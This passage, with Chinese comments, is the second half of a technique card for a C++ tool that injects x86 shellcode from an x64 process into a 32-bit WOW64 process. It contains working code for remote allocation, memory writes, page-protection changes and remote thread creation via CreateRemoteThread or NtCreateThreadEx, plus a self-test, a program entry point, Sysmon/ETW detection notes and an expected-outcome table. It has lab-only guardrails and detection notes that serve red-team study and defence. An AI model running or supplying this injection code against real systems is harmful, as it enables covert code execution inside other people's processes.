        out.clear(); throw CardError(1, "E_ARG", "shellcode_x86_file starts with MZ (PE file, not raw x86 shellcode)");
    }
    // 日志只记录长度（D02 脱敏规则允许 bytes），不记录十六进制载荷或摘要原文。
    emitLog(1, "INFO", "payload.loaded", 0, "x86 shellcode test file loaded", nullptr, static_cast<long long>(out.size()));
}
// isValidWow64CodeRange：判断 [base, base+size) 是否严格位于 4GB 以下；输入基址与字节数，返回布尔值，纯算术不访问内存。
bool isValidWow64CodeRange(uint64_t base, uint64_t size) {
    return size > 0 && base < kFourGb && size <= (kFourGb - base);  // size <= kFourGb-base 同时防加法溢出
}
// prepareRemoteRxBuffer：在目标内分配 RW、写入 x86 字节并改为 RX；成功返回远程基址（此后归目标保留，调用方不负责释放），失败释放远程页后抛异常。
// 失败分支：VirtualAllocEx 失败 E_INTERNAL(2) 或 E_PERM(4)；基址/末端不在 4GB 以下 E_VERIFY(3)；写短/写失败 E_INTERNAL(2) 或 E_PERM(4)；改 RX 失败同理。
void* prepareRemoteRxBuffer(HANDLE hProc, const std::vector<BYTE>& data) {
    SIZE_T size = data.size();
    void* base = VirtualAllocEx(hProc, nullptr, size, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!base) throwWin32(2, "E_INTERNAL", "VirtualAllocEx in WOW64 target", GetLastError());
    // WOW64 用户态地址空间天然 <4GB；仍显式验证 64 位地址值与末端，防任何异常分配落到 32 位 Eip 不可表达处。
    if (!isValidWow64CodeRange(reinterpret_cast<uint64_t>(base), size)) {
        VirtualFreeEx(hProc, base, 0, MEM_RELEASE);
        throw CardError(3, "E_VERIFY", "VirtualAllocEx returned region not wholly below 4GB; remote block freed");
    }
    emitLog(1, "INFO", "alloc.low4gb", 0, "VirtualAllocEx RW below 4GB verified: base=" + hexU64(reinterpret_cast<uint64_t>(base)),
        nullptr, static_cast<long long>(size));
    SIZE_T written = 0;
    BOOL wok = WriteProcessMemory(hProc, base, data.data(), size, &written);
    if (!wok) {
        DWORD e = GetLastError(); VirtualFreeEx(hProc, base, 0, MEM_RELEASE);  // 先取错误码再释放，线程尚未创建释放安全
        throwWin32(3, "E_VERIFY", "WriteProcessMemory failed", e);
    }
    if (written != size) {  // 短写属于 I/O/内部失败，释放整块避免残缺指令被取指
        VirtualFreeEx(hProc, base, 0, MEM_RELEASE);
        throw CardError(2, "E_INTERNAL", "WriteProcessMemory short write: got " + std::to_string(written) + " of " + std::to_string(size));
    }
    emitLog(1, "INFO", "memory.written", 0, "WriteProcessMemory full length written", nullptr, static_cast<long long>(written));
    DWORD oldProt = 0;
    if (!VirtualProtectEx(hProc, base, size, PAGE_EXECUTE_READ, &oldProt)) {  // RX(0x20) 替代 RWX，消除执行页可写面
        DWORD e = GetLastError(); VirtualFreeEx(hProc, base, 0, MEM_RELEASE);
        throwWin32(3, "E_VERIFY", "VirtualProtectEx PAGE_EXECUTE_READ failed", e);
    }
    if (!FlushInstructionCache(hProc, base, size)) {
        DWORD e = GetLastError(); VirtualFreeEx(hProc, base, 0, MEM_RELEASE);
        throwWin32(2, "E_INTERNAL", "FlushInstructionCache failed", e);
    }
    emitLog(1, "INFO", "protect.rx", 0, "remote pages changed PAGE_READWRITE -> PAGE_EXECUTE_READ");
    return base;
}
```
条件：见卡头前提；本段另需目标进程未被 ACG（`ProcessDynamicCodePolicy` 禁止动态代码生成）或强制签名策略阻止私有可执行页；若目标启用了此类策略，`VirtualAllocEx` 或 `VirtualProtectEx` 失败并进入释放回滚。
检测/噪声：`VirtualAllocEx`/`VirtualProtectEx`/`WriteProcessMemory` 对应 ETW-TI `NtAllocateVirtualMemory`/`NtProtectVirtualMemory`/`NtWriteVirtualMemory`；Sysmon 10 已在 `OpenProcess` 时记录，Sysmon 7 不为 `MEM_PRIVATE` 页触发 ImageLoad；保护序列是 `RW(0x04)` → 写入 → `RX(0x20)`，不出现 RWX。

### 11. 32 位远程线程创建（`CreateRemoteThread` 或 `NtCreateThreadEx`）与退出观测

本段以低 4GB 的 `remoteBase` 为起点创建目标内线程。x64 注入器传入的 `LPTHREAD_START_ROUTINE` 数值 `< 0x100000000`；内核识别目标为 WOW64 进程后以 32 位线程上下文（`Eip` 取低 32 位）启动。`observeNewThread` 在 3000 ms 窗口内只观察不干预：正常退出记录退出码，以 `≥0xC0000000` 异常状态码退出（如 `0xC0000005`/`0xC000001D`）说明载荷执行故障，返回 `faulted=true` 供上层退出 3；超时只提示保留远程页。

```cpp
// WOW64跨架构注入.cpp 第 11/13 段：32 位远程线程创建与退出观测
// createWow64RemoteThread：在低 4GB 的 remoteBase 创建目标线程；useNtCreate=false 走 CreateRemoteThread，true 走 ntdll!NtCreateThreadEx。
// 成功返回远程线程句柄（调用方负责 CloseHandle，远程页须保留）；失败不返回句柄并抛 CardError，此时没有新线程存在，调用方可安全释放远程页。
HANDLE createWow64RemoteThread(HANDLE hProc, void* remoteBase, bool useNtCreate) {
    uint64_t addr = reinterpret_cast<uint64_t>(remoteBase);
    if (!isValidWow64CodeRange(addr, 1))  // 第二道防线：拒绝 >=4GB 入口，避免传给 32 位 Eip 被截断后崩溃
        throw CardError(3, "E_VERIFY", "remote thread start address not representable in 32-bit Eip");
    // 函数指针数值 <4GB：内核按 WOW64 目标机器类型初始化 32 位上下文（Eip=低32位地址，Cs=0x23），从 32 位 ntdll 启动包装进入。
    LPTHREAD_START_ROUTINE start = reinterpret_cast<LPTHREAD_START_ROUTINE>(remoteBase);
    if (!useNtCreate) {
        DWORD newTid = 0;
        HANDLE ht = CreateRemoteThread(hProc, nullptr, 0, start, nullptr, 0, &newTid);  // lpParameter=nullptr，flags=0 立即运行
        if (!ht) throwWin32(2, "E_INTERNAL", "CreateRemoteThread failed", GetLastError());
        emitLog(1, "INFO", "thread.created", 0, "32-bit remote thread via CreateRemoteThread: start=" + hexU64(addr) +
            " below_4gb=1 tid=" + std::to_string(newTid));
        return ht;
    }
    HMODULE ntdll = GetModuleHandleW(L"ntdll.dll");
    auto ntct = ntdll ? reinterpret_cast<PFN_NT_CREATE_THREAD_EX>(GetProcAddress(ntdll, "NtCreateThreadEx")) : nullptr;
    if (!ntct) throw CardError(2, "E_INTERNAL", "NtCreateThreadEx export not found in ntdll");
    HANDLE ht = nullptr;
    // 句柄只申请 SYNCHRONIZE|THREAD_QUERY_LIMITED_INFORMATION 供等待与退出码读取；CreateFlags=0 立即运行，栈参数全 0 取默认。
    NTSTATUS st = ntct(&ht, SYNCHRONIZE | THREAD_QUERY_LIMITED_INFORMATION, nullptr, hProc, start, nullptr, 0, 0, 0, 0, nullptr);
    if (st < 0 || !ht) {
        if (ht) CloseHandle(ht);  // 防御：非 0 NTSTATUS 下若意外返回句柄则关闭，防泄漏
        uint32_t u32 = static_cast<uint32_t>(st);
        if (u32 == 0xC0000022u) throw CardError(4, "E_PERM", "NtCreateThreadEx STATUS_ACCESS_DENIED (0xC0000022)");
        throw CardError(2, "E_INTERNAL", "NtCreateThreadEx failed NTSTATUS=" + hexU64(static_cast<uint32_t>(st)));
    }
    DWORD newTid = GetThreadId(ht);  // Vista+ 系统 API：用已获 THREAD_QUERY_LIMITED_INFORMATION 的句柄取 TID
    emitLog(1, "INFO", "thread.created", 0, "32-bit remote thread via NtCreateThreadEx: start=" + hexU64(addr) +
        " below_4gb=1 tid=" + std::to_string(newTid));
    return ht;
}
// observeNewThread：对刚创建的远程线程做最长 3000 ms 的非破坏性观察并写日志；faulted 输出参数标记是否观察到异常状态退出码。
// 返回值无；只关闭线程句柄由调用方完成，绝不结束目标进程或调用 TerminateThread，也绝不在这里 VirtualFreeEx 远程页。
void observeNewThread(HANDLE hThread, bool& faulted) {
    faulted = false;
    DWORD w = WaitForSingleObject(hThread, 3000);  // 固定 3000ms 观察窗：覆盖 5 字节无害桩立即返回的情况
    if (w == WAIT_OBJECT_0) {
        DWORD code = 0;
        if (!GetExitCodeThread(hThread, &code)) { emitLog(2, "WARN", "thread.wait_timeout", 0, "GetExitCodeThread failed"); return; }
        if (code >= 0xC0000000u) {  // NT 状态码高位 11 为异常/错误（如 0xC0000005 访问违例、0xC000001D 非法指令）
            faulted = true;
            emitLog(2, "WARN", "thread.faulted", 3, "remote thread exited with exception status=" + hexU64(code) +
                " (possible 64-bit code in WOW64 target, bad address, or non-ret4 stack imbalance); page kept");
            return;
        }
        emitLog(1, "INFO", "thread.exited", 0, "remote thread exited cleanly: exit_code=" + hexU64(code) +
            " remote_page_kept=1 (expected 0x0 for xor eax,eax; ret 4 stub)");
        return;
    }
    // WAIT_TIMEOUT 或等待失败均不杀线程、不释放页；无限循环/驻留载荷在本窗口内继续运行属预期。
    emitLog(2, "WARN", "thread.wait_timeout", 0, w == WAIT_TIMEOUT ?
        "remote thread still running after 3000ms observation window; remote RX page intentionally kept" :
        "WaitForSingleObject failed; remote RX page intentionally kept: " + winErr(GetLastError()));
}
```
条件：见卡头前提；`CreateRemoteThread` 需 `PROCESS_CREATE_THREAD`，`NtCreateThreadEx` 另由内核检查跨进程句柄与目标机器类型；本卡不在 `CreateFlags` 中传挂起标志，因此线程创建成功后即可能立即执行。
检测/噪声：`CreateRemoteThread` 与 `NtCreateThreadEx` 跨进程建线程都会进入内核 `PsSetCreateThreadNotifyRoutine` 回调，通常均产生 Sysmon 8（`SourceImage` 为 x64 注入器、`TargetImage` 为 32 位目标、`StartAddress` 为 `<0x100000000` 的数值，`StartModule`/`StartFunction` 因 `MEM_PRIVATE` 页无模块归属而为空）；ETW-TI 可捕获 `NtCreateThreadEx` 内核事件。新线程立即退出时 Sysmon 8 依然保留记录，不能用「目标没有常驻新线程」排除本次注入。
### 12. 离线自检（纯本地模拟与重定向探针）

本段实现 `--selftest` 的全部断言，**不调用** `OpenProcess`、`OpenThread`、`VirtualAllocEx` 或 `ReadProcessMemory`。它在本地字节数组上核对 `PEB32+0x08` 的 4 字节读取与 `PEB64+0x10` 的区别，验证 `isValidWow64CodeRange` 的边界条件，用两个纯数值例子演示「高于 4GB 地址截断为低 32 位 `Eip`」和「`48 B8 <imm64>` 在 32 位下先 `dec eax` 再 `mov eax, imm32` 导致指令边界从 10 字节错到第 6 字节」，随后测试路径/注册表/`Sysnative` 换算与 MiniJson 解析，最后调用 `probeFsRedirectionInSelf` 实测 x64 下 `Wow64DisableWow64FsRedirection` 返回失败。

```cpp
// WOW64跨架构注入.cpp 第 12/13 段：离线自检（纯本地模拟与重定向探针）
// requireLocal：自检断言辅助；cond 为 false 时抛 CardError(3,"E_VERIFY") 终止自检，不依赖编译期 NDEBUG 会移除的 assert。
void requireLocal(bool cond, const char* what) {
    if (!cond) throw CardError(3, "E_VERIFY", std::string("selftest assertion failed: ") + what);
}
// runSelfTest：执行全部本地自检断言并输出 stdout 摘要；不打开目标进程/线程、不分配远程内存；断言失败抛 CardError(3,"E_VERIFY")。
void runSelfTest() {
    emitLog(1, "INFO", "selftest.begin", 0, "offline selftest begin (no OpenProcess, no remote memory)");
    // 1) WOW64_CONTEXT 字段宽度与 ContextFlags 数值核对：Eip/Esp 为 32 位 DWORD，CONTROL 标志为 0x00010001。
    WOW64_CONTEXT wc{}; wc.ContextFlags = WOW64_CONTEXT_CONTROL; wc.Eip = 0x12345678u; wc.Esp = 0x0019F000u;
    requireLocal(sizeof(wc.Eip) == 4 && sizeof(wc.Esp) == 4, "WOW64_CONTEXT Eip/Esp must be 32-bit DWORD");
    requireLocal(wc.ContextFlags == 0x00010001u, "WOW64_CONTEXT_CONTROL value must be 0x00010001");
    // 2) 本地模拟 PEB32：在偏移 0x08 写 4 字节 ImageBaseAddress，按 64 位地址 peb32+0x08 读取 4 字节比对；对照 x64 偏移 0x10。
    BYTE fakePeb32[32] = {}; const uint32_t expectedBase = 0x00400000u;
    std::memcpy(fakePeb32 + kPeb32ImageBaseOffset, &expectedBase, 4);  // 偏移 4..7 为填充，0x08..0x0B 才是 32 位基址
    uint32_t readBack = 0; std::memcpy(&readBack, fakePeb32 + 0x08, 4);  // 4 字节读，不读 8 字节避免串入 +0x0C 的 Ldr 指针
    requireLocal(readBack == expectedBase && kPeb32ImageBaseOffset == 0x08ULL, "PEB32+0x08 4-byte read model");
    uint64_t samplePebAddr = 0x0037F000ULL;  // 模拟 32 位 PEB 地址值，验证 64 位地址表达式加偏移结果
    requireLocal(samplePebAddr + kPeb32ImageBaseOffset == 0x0037F008ULL && kPeb32ImageBaseOffset != 0x10ULL,
        "64-bit remote pointer arithmetic + 0x08 vs x64 PEB offset 0x10");
    // 3) 低 4GB 合法区间检查：半开区间末端允许恰好等于 4GB（最后一个字节 0xFFFFFFFF），跨过 4GB 或基址 >=4GB 均拒绝。
    requireLocal(isValidWow64CodeRange(0x7FF80000ULL, 4096), "normal low4gb range should pass");
    requireLocal(isValidWow64CodeRange(0xFFFF0000ULL, 0x20000), "range ending exactly at 0x100000000 should pass");
    requireLocal(!isValidWow64CodeRange(0xFFFF0000ULL, 0x20001) && !isValidWow64CodeRange(kFourGb, 4096),
        "range crossing 4GB or starting at >=4GB must fail");
    // 3b) 失败分支建模：若把 >=4GB 的远程入口交给 32 位 Eip，只有低 32 位被装入（此处 0x1012340000 截为 0x1234000），跳错地址。
    uint64_t badHighAddr = 0x0000000101234000ULL; uint32_t truncatedEip = static_cast<uint32_t>(badHighAddr);
    requireLocal(truncatedEip == 0x01234000u && static_cast<uint64_t>(truncatedEip) != badHighAddr,
        "32-bit Eip truncation model for address >=4GB");
    // 4) 指令宽度错位建模：x64 `movabs rax,0x12345678` 编码 48 B8 78 56 34 12 00 00 00 00 共 10 字节。
    const BYTE movabsX64[10] = {0x48, 0xB8, 0x78, 0x56, 0x34, 0x12, 0x00, 0x00, 0x00, 0x00};
    // 在 32 位解码器里 0x48 不是 REX 而是 1 字节 `dec eax`；下一条 0xB8 是 `mov eax, imm32` 长 5 字节，两条后游标落在 1+5=6 而非 10。
    size_t offAfterDecEax = (movabsX64[0] >= 0x48 && movabsX64[0] <= 0x4F) ? 1 : 0;
    size_t offAfterMovEaxImm32 = offAfterDecEax + ((movabsX64[offAfterDecEax] == 0xB8) ? 5 : 0);
    requireLocal(offAfterMovEaxImm32 == 6 && offAfterMovEaxImm32 != 10, "x64 REX byte decodes as dec eax in 32-bit and misaligns stream");
    // 5) 文件系统/注册表视角换算与 Sysnative 构造核对（纯字符串，不写磁盘与注册表）。
    requireLocal(mapSystem32ForWow64Target("C:\\Windows\\System32\\foo.dll") == "C:\\Windows\\SysWOW64\\foo.dll", "System32->SysWOW64 mapping");
    requireLocal(mapSystem32ForWow64Target("C:\\Windows\\SysWOW64\\a.dll") == "C:\\Windows\\SysWOW64\\a.dll", "existing SysWOW64 unchanged");
    requireLocal(mapSystem32ForWow64Target("C:\\Windows\\Sysnative\\cmd.exe") == "C:\\Windows\\Sysnative\\cmd.exe", "Sysnative not rewritten");
    requireLocal(mapSystem32ForWow64Target("C:\\Tools\\System32Old\\a.dll") == "C:\\Tools\\System32Old\\a.dll", "non-component System32Old untouched");
    requireLocal(mapRegistryForWow64Target("HKLM\\Software\\CSKF\\Lab") == "HKLM\\Software\\WOW6432Node\\CSKF\\Lab", "HKLM Software->WOW6432Node");
    requireLocal(mapRegistryForWow64Target("HKLM\\Software") == "HKLM\\Software\\WOW6432Node", "bare HKLM\\Software mapping");
    requireLocal(mapRegistryForWow64Target("HKLM\\Software\\WOW6432Node\\CSKF") == "HKLM\\Software\\WOW6432Node\\CSKF", "no double WOW6432Node");
    requireLocal(mapRegistryForWow64Target("HKCU\\Software\\CSKF") == "HKCU\\Software\\CSKF", "HKCU Software not mapped to WOW6432Node");
    requireLocal(buildSysnativePath("%SystemRoot%\\System32\\cmd.exe") == "%SystemRoot%\\Sysnative\\cmd.exe", "Sysnative path build");
    // 6) MiniJson 本地解析核对：正常对象提取数字 token，重复键对象必须解析失败。
    std::string good = "{\"target_pid\": 1234, \"log_level\": \"WARN\"}"; ParsedJson pjGood;
    MiniJson mGood(good, pjGood); FieldSlot pidSlot;
    requireLocal(mGood.parse() && findJsonField(pjGood, "target_pid", pidSlot) && pidSlot.isNumber && pidSlot.str == "1234",
        "MiniJson valid object extraction");
    std::string dup = "{\"a\":1,\"a\":2}"; ParsedJson pjDup; MiniJson mDup(dup, pjDup);
    requireLocal(!mDup.parse(), "MiniJson must reject duplicate keys");
    // 7) 在 x64 当前进程试调 Wow64DisableWow64FsRedirection：预期返回 FALSE，证明它只影响 WOW64 进程自身且按线程生效。
    bool fsDisabled = probeFsRedirectionInSelf();
    requireLocal(!fsDisabled, "Wow64DisableWow64FsRedirection should fail in x64 process");
    std::printf("selftest ok: peb32_img_off=0x08(read=4B) ctx_flags=0x%x eip_bits=%zu\n", 0x10001, sizeof(wc.Eip) * 8);
    std::printf("selftest ok: low4gb_guard=1 trunc_demo_eip=0x%08x decodes_64bit_movabs_end=10_but_32bit_pos=%zu redir_map=1 sysnative=1 fs_redir_x64_probe=false\n",
        truncatedEip, offAfterMovEaxImm32);
    emitLog(1, "INFO", "selftest.ok", 0, "all offline selftest assertions passed; no target process opened");
}
```
条件：见卡头前提；`--selftest` 不需要显式 `<TARGET_PID>`/`<TARGET_TID>`（不触碰外部进程），不读取 `<SHELLCODE_X86_FILE>` 文件；本段唯一外部系统调用探针是第 7 步对本进程当前线程调用一次 `Wow64DisableWow64FsRedirection`。
检测/噪声：自检只在注入器本进程内产生极少量文件读取（若加载了配置文件）和本地日志输出；不打开其它进程句柄，不产生 Sysmon 8/10、不产生远程内存分配或线程上下文遥测。

### 13. 目标侧流程编排与程序入口

本段把前面各段串成三种运行模式并统一异常出口。`runInspectTarget` 在目标非 WOW64 时走 `arch.non_wow64` → `probeNonWow64ContextError`（实测 `ERROR_INVALID_PARAMETER` 87 后退出 3），在 WOW64 目标上只做只读观测与上下文原值回写。`runInjectTarget` 先读并校验本地载荷文件，再打开目标、做架构/护栏核对（非 WOW64 在任何写入前拒绝）、PEB 与上下文核对，最后分配低 4GB RX 缓冲并创建 32 位远程线程；若建线程抛异常则释放远程页，一旦线程创建成功则保留远程页。`main` 捕获 `CardError`、标准异常与未知异常并映射到 D02 退出码 0–4。

```cpp
// WOW64跨架构注入.cpp 第 13/13 段：目标侧流程编排与程序入口
// runInspectTarget：只读观测模式；输入 Options 与 RuntimeConfig，成功返回 0，失败抛 CardError；对非 WOW64 目标实测 87 错误后抛 E_VERIFY(3)。
int runInspectTarget(const Options& o, const RuntimeConfig& cfg) {
    (void)o; isLocalInjectorX64();
    HandleGuard hp(openTargetProcess(cfg.pid, kProcAccessInspect));  // 0x1410：无写内存、无建线程权限
    checkProcessGuardrails(hp.h);
    uint16_t pm = 0, nm = 0; bool wow = queryWow64Arch(hp.h, pm, nm);
    if (!wow) {  // 非 WOW64 分支：不读 peb32、不读 PEB+0x08，只演示 Wow64GetThreadContext 的 ERROR_INVALID_PARAMETER
        emitLog(2, "WARN", "arch.non_wow64", 3, "target is not WOW64 x86: processMachine=" + hexU64(pm) + " nativeMachine=" + hexU64(nm));
        probeNonWow64ContextError(cfg.pid, cfg.tid);  // 内部记录日志后抛出 E_VERIFY(3)，不会返回
        return 3;
    }
    emitLog(1, "INFO", "arch.checked", 0, "wow64 target confirmed: processMachine=" + hexU64(pm) + " nativeMachine=" + hexU64(nm) + " local_x64=1");
    uint64_t peb32 = 0; uint32_t imgBase = 0;
    readWow64PebImageBase(hp.h, peb32, imgBase);
    emitLog(1, "INFO", "peb32.read", 0, "peb32=" + hexU64(peb32) + " image_base32=" + hexU64(imgBase) + " offset=0x08 read_bytes=4");
    observeWow64Modules(cfg.pid);
    contextRoundtripWow64(cfg.pid, cfg.tid);  // 读取 Eip/Esp 并原值回写，SuspendGuard 退回挂起计数
    std::printf("inspect ok: wow64=1 pid=%lu tid=%lu image_base32=%s no_remote_memory_written=1\n",
        static_cast<unsigned long>(cfg.pid), static_cast<unsigned long>(cfg.tid), hexU64(imgBase).c_str());
    emitLog(1, "INFO", "inspect.ok", 0, "inspect-only observation and context roundtrip completed");
    return 0;
}
// runInjectTarget：完整跨架构注入链；成功返回 0；在创建线程前失败释放远程内存，线程创建成功后保留远程 RX 页；远端异常退出码抛 E_VERIFY(3)。
int runInjectTarget(const Options& o, const RuntimeConfig& cfg) {
    auto t0 = std::chrono::steady_clock::now(); isLocalInjectorX64();
    std::vector<BYTE> payload; loadShellcodeX86(cfg.shellPath, payload);  // 先验证本地载荷文件，避免带着坏文件去碰目标
    HandleGuard hp(openTargetProcess(cfg.pid, kProcAccessFull));  // 0x143A：含 CREATE_THREAD/VM_OP/VM_READ/VM_WRITE/QUERY_*
    checkProcessGuardrails(hp.h);
    uint16_t pm = 0, nm = 0; bool wow = queryWow64Arch(hp.h, pm, nm);
    if (!wow) {  // 完整模式遇到非 WOW64 目标直接拒绝：不分配、不写内存、不挂起线程（87 演示留给 --inspect-only）
        emitLog(2, "WARN", "arch.non_wow64", 3, "refusing full injection into non-WOW64 target: processMachine=" + hexU64(pm));
        throw CardError(3, "E_VERIFY", "target is not WOW64 x86 (processMachine != IMAGE_FILE_MACHINE_I386)");
    }
    emitLog(1, "INFO", "arch.checked", 0, "wow64 target confirmed for injection: processMachine=" + hexU64(pm) + " nativeMachine=" + hexU64(nm));
    uint64_t peb32 = 0; uint32_t imgBase = 0;
    readWow64PebImageBase(hp.h, peb32, imgBase);  // 确认 32 位 PEB 与映像基址可读且结构合理
    emitLog(1, "INFO", "peb32.read", 0, "peb32=" + hexU64(peb32) + " image_base32=" + hexU64(imgBase) + " offset=0x08 read_bytes=4");
    observeWow64Modules(cfg.pid);
    contextRoundtripWow64(cfg.pid, cfg.tid);  // 用 WOW64_CONTEXT_CONTROL 验证 32 位 Eip/Esp 读写通路（原值回写）
    void* remote = prepareRemoteRxBuffer(hp.h, payload);  // 内部失败已自行 VirtualFreeEx；返回成功即已改 RX 且 <4GB
    HANDLE thRaw = nullptr;
    try { thRaw = createWow64RemoteThread(hp.h, remote, o.useNtCreate); }  // 内核识别 WOW64 目标，按 32 位 Eip 创建线程
    catch (...) { VirtualFreeEx(hp.h, remote, 0, MEM_RELEASE); throw; }  // 尚未创建任何线程：释放 RX 页安全无残留
    HandleGuard ht(thRaw);  // 线程已存在：从此保留远程页，绝不在等待前 VirtualFreeEx
    bool faulted = false; observeNewThread(ht.h, faulted);
    long long durMs = static_cast<long long>(std::chrono::duration_cast<std::chrono::milliseconds>(
        std::chrono::steady_clock::now() - t0).count());
    if (faulted) throw CardError(3, "E_VERIFY", "remote thread faulted inside WOW64 target (exception exit code >=0xC0000000); remote page kept for review");
    std::printf("inject ok: wow64_target=1 start_below_4gb=1 thread_created=1 remote_rx_page_retained=1 (reclaim by stopping lab PID %lu)\n",
        static_cast<unsigned long>(cfg.pid));
    emitLog(1, "INFO", "inject.ok", 0, "wow64 cross-arch injection chain completed; terminate lab process to reclaim remote page", nullptr, -1, durMs);
    return 0;
}
// run：解析命令行、合并配置、校验模式组合与显式参数约束并分发到自检/只读/完整模式；成功返回 0，业务失败抛 CardError。
int run(int argc, char** argv) {
    Options o = parseArgs(argc, argv);
    if (o.selftest && o.inspectOnly) throw CardError(1, "E_ARG", "--selftest and --inspect-only are mutually exclusive");
    RuntimeConfig cfg = loadConfig(o);
    if (!o.selftest) {  // 目标侧模式强制要求显式 PID/TID，禁止拿默认示意值 1234/4321 去撞系统进程
        if (!cfg.explicitPid || !cfg.explicitTid)
            throw CardError(1, "E_ARG", "target_pid and target_tid must be explicitly set by cli/env/JSON");
        if (cfg.pid <= 4 || cfg.pid == GetCurrentProcessId() || cfg.tid == 0 || cfg.tid == GetCurrentThreadId())
            throw CardError(1, "E_ARG", "PID/TID values are reserved or self IDs");
        if (!o.inspectOnly && !o.labOwned)
            throw CardError(1, "E_ARG", "full injection mode requires explicit --lab-owned confirmation");
    }
    std::string mode = o.selftest ? "selftest" : (o.inspectOnly ? "inspect" : "inject");
    emitLog(1, "INFO", "config.loaded", 0, "config loaded: pid=" + std::to_string(cfg.pid) + " tid=" + std::to_string(cfg.tid) +
        " mode=" + mode + " log_level=" + cfg.logLevel + " json_loaded=" + (cfg.jsonLoaded ? "1" : "0"));
    if (o.selftest) { runSelfTest(); return 0; }
    if (o.inspectOnly) return runInspectTarget(o, cfg);
    return runInjectTarget(o, cfg);
}
}  // namespace
// main：程序入口，调用 run 并分层捕获 CardError、std::exception 与未知异常，统一写 stderr fatal 日志并返回 D02 退出码 0–4。
int main(int argc, char** argv) {
    try { return run(argc, argv); }  // 业务逻辑集中在匿名命名空间 run，main 只负责统一日志与退出码
    catch (const CardError& e) {
        emitLog(3, "ERROR", "fatal", e.code, "aborted", (e.shortCode + ": " + e.detail).c_str());
        return e.code;
    } catch (const std::exception& e) {  // 未预期标准异常（如内存分配失败）归 E_INTERNAL(2)
        emitLog(3, "ERROR", "fatal", 2, "aborted: unexpected standard exception", e.what());
        return 2;
    } catch (...) {  // 未知异常不泄漏内部内容，同样按 E_INTERNAL(2) 兜底
        emitLog(3, "ERROR", "fatal", 2, "aborted: unknown exception");
        return 2;
    }
}
```
条件：见卡头前提；完整模式必须同时满足 `processMachine == IMAGE_FILE_MACHINE_I386`、本进程为 x64、`--lab-owned` 显式确认、载荷文件合法、目标进程具备动态代码生成能力。若载荷未直接按线程约定返回而是调用 `ExitThread` 或进入驻留循环，远程 RX 页同样保留至进程结束。
检测/噪声：成功注入主链的系统侧信号依次是 `OpenProcess(0x143A)`（Sysmon 10）→ 跨进程读 PEB/内存与线程上下文操作（ETW-TI / EDR，部分无 Sysmon 事件）→ 远程分配/写入/RX 改保护（ETW-TI、EDR）→ 跨进程创建 32 位线程（Sysmon 8 + 内核线程回调）；`--selftest` 不触发上述任何跨进程事件。

## 预期行为与失败分支

下表汇总本卡程序在隔离靶场中的预期行为与失败分支（均为静态推导的预期，非本机实测结果；表中 PID/TID 不绑定任何真实主机）：

| 情况 | 程序行为与目标侧结果 | 退出码 | 短码 / 主要日志 |
| --- | --- | --- | --- |
| `--help` | 打印用法后 `std::exit(0)`，不读配置文件、不碰目标进程 | 0 | `E_OK`（无日志） |
| `--selftest` | 四层合并与本地断言全部通过；`Wow64DisableWow64FsRedirection` 在 x64 下返回 `FALSE`；`stdout` 两行 `selftest ok: ...`，`stderr` 有 `selftest.ok` | 0 | `E_OK`（`selftest.begin`/`selftest.fs_redir_probe`/`selftest.ok`） |
| `--inspect-only` 作用于自建 WOW64 目标 | `processMachine=0x14C`；读出 `peb32` 与 `ImageBaseAddress`；记录 `SysWOW64` 模块计数；对 `<TARGET_TID>` 挂起→读 `Eip/Esp`→原值回写→一次 `ResumeThread`；目标内存无写入、无线程控制流改变 | 0 | `E_OK`（`arch.checked`、`peb32.read`、`context.wow64_read`、`context.wow64_writeback`、`inspect.ok`） |
| `--inspect-only` 作用于非 WOW64（如原生 x64）自建目标 | `processMachine != 0x14C`（原生 x64 为 `UNKNOWN=0`）；不读 PEB32；实测 `Wow64GetThreadContext` 返回 `FALSE` 且 `err=Win32 error 87`，随后抛 `E_VERIFY` | 3 | `E_VERIFY`（`arch.non_wow64`、`context.non_wow64_error`、`fatal`） |
| 完整模式对自建 WOW64 目标 + 5 字节测试桩（`31 C0 C2 04 00`） | 架构/PEB/上下文核对通过 → 低 4GB RW 分配写入后改 RX → 默认 `CreateRemoteThread`（或 `--use-ntcreate`）从该 32 位地址启动 32 位线程 → 新线程通常毫秒级以退出码 `0` 退出 → 程序关闭句柄退出 0，远程 RX 页保留在目标内 | 0 | `E_OK`（`alloc.low4gb` → `memory.written` → `protect.rx` → `thread.created` → `thread.exited` → `inject.ok`） |
| 完整模式遇到非 WOW64 目标 | 在 `VirtualAllocEx` 与挂起线程之前拒绝，目标内存与线程状态完全不变（`Wow64GetThreadContext` 的 87 契约只在 `--inspect-only` 演示） | 3 | `E_VERIFY`（`arch.non_wow64` + `fatal`） |
| 误把 64 位裸 shellcode 放进 `<SHELLCODE_X86_FILE>`（非 `MZ`） | 程序只能按长度与非 MZ 校验，无法可靠静态分辨 32/64 位裸指令；远程线程创建成功（程序可能已打出 `thread.created`），但 32 位 `Eip` 按 32 位语义解码 `0x48` 等 REX 字节导致指令流错位，线程以 `0xC000001D`/`0xC0000005` 等异常码退出或目标进程崩溃；观察窗内捕获到异常退出码时本程序退出 3，远程页保留供内存复盘 | 3（线程在 3 秒内以异常码退出并被观测到时）；若目标进程崩溃或线程超 3 秒未结束则本程序可能返回 0 或先因目标退出失败返回 2 | `E_VERIFY` / `E_INTERNAL`（`thread.faulted` 或后续 `fatal`）；目标侧出现应用程序错误事件 1000、WER 1001 与可能的进程终止 |
| 把高于 4GB（`≥0x100000000`）的地址当 32 位起点传入 | 本程序在两处（分配后与建线程前）用 `isValidWow64CodeRange` 拦截，绝不把 `≥4GB` 起点交给 `CreateRemoteThread`/`NtCreateThreadEx`；若在其它实现中强行传入，32 位 `Eip` 只取低 32 位而跳到无关地址，触发 `STATUS_ACCESS_VIOLATION`（`0xC0000005`）使目标进程崩溃 | 本卡：3（`E_VERIFY`） | `E_VERIFY`（`fatal`）；绕过本卡检查的其他工具会产生目标侧崩溃与 WER 事件 |
| 32 位注入器试图对 64 位目标用 `CreateRemoteThread` | 本卡以 `static_assert` 强制 x64 编译，不存在 32 位注入器入口；若另用 32 位注入器对 64 位目标执行，32 位 WOW64 调用方无法构造 64 位入口上下文与传递 >4GB 指针，`CreateRemoteThread` 失败（常见 `ERROR_INVALID_PARAMETER`）或目标线程上下文初始化失败。替代方式：经 `%SystemRoot%\Sysnative\` 启动系统 64 位工具或由自建的 64 位 helper/代理执行 | 本卡：不适用（32 位编译在 `static_assert` 失败） | 其他 32 位工具侧常见 `ERROR_INVALID_PARAMETER`（87） |
